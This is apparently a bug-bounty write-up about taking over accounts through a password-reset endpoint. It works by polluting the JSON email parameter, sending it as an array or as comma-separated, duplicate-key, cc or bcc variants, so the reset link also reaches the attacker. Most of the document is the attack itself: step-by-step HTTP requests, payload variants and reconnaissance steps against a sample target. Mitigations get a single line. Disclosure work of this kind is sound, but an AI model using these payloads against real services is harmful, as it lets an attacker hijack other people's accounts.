# Password Reset ATO via JSON Array Email Parameter Pollution

## Overview

Reset endpoint accepts `"email"` string. Change to array `["victim@gmail.com","attacker@gmail.com"]` → server sends identical reset link to both → attacker resets victim's password.

---

## How It Works

1. Forgot-password endpoint accepts: `{"email":"victim@gmail.com","token":"..."}`
2. Changing to array: `{"email":["victim@gmail.com","attacker@gmail.com"]}`
3. Server processes both emails, sends identical reset link to both
4. Attacker receives same link, resets password

HTTP Parameter Pollution applied to JSON bodies — exploits lack of strict type checking.

---

## Exploit

### Step 1: Capture reset request

```http
POST /api/forgot-password HTTP/1.1
Host: target.com
Content-Type: application/json

{"email":"victim@gmail.com","token":"some_random_token"}
```

### Step 2: Inject attacker email as JSON array

```http
POST /api/forgot-password HTTP/1.1
Host: target.com
Content-Type: application/json

{"email":["victim@gmail.com","attacker@gmail.com"],"token":"some_random_token"}
```

### Step 3: Check attacker's inbox

Reset link arrives in both inboxes. Attacker resets victim's password.

### Alternative pollution techniques

```json
// Comma-separated in string
{"email":"victim@gmail.com,attacker@gmail.com"}

// Multiple email keys
{"email":"victim@gmail.com","email":"attacker@gmail.com"}

// CC/BCC style
{"email":"victim@gmail.com","cc":"attacker@gmail.com"}

{"email":"victim@gmail.com","bcc":"attacker@gmail.com"}
```

---

## Reconnaissance

```bash
# ID password reset endpoints
# Capture reset request, examine JSON body structure
# Test different data types: string → array, string → object
# Try adding additional email-related params (cc, bcc, to)
# Check if reset token is identical across recipients
```

---

## Notes / Limitations

- Works when server iterates email value without strict type checking
- Some frameworks auto-handle array inputs from JSON (common issue)
- Reset token must be identical for both recipients — if separate tokens per email, attack fails
- Mitigations: enforce string type on email param, validate single email format, generate unique tokens per recipient
- Bounty awarded: $3,000
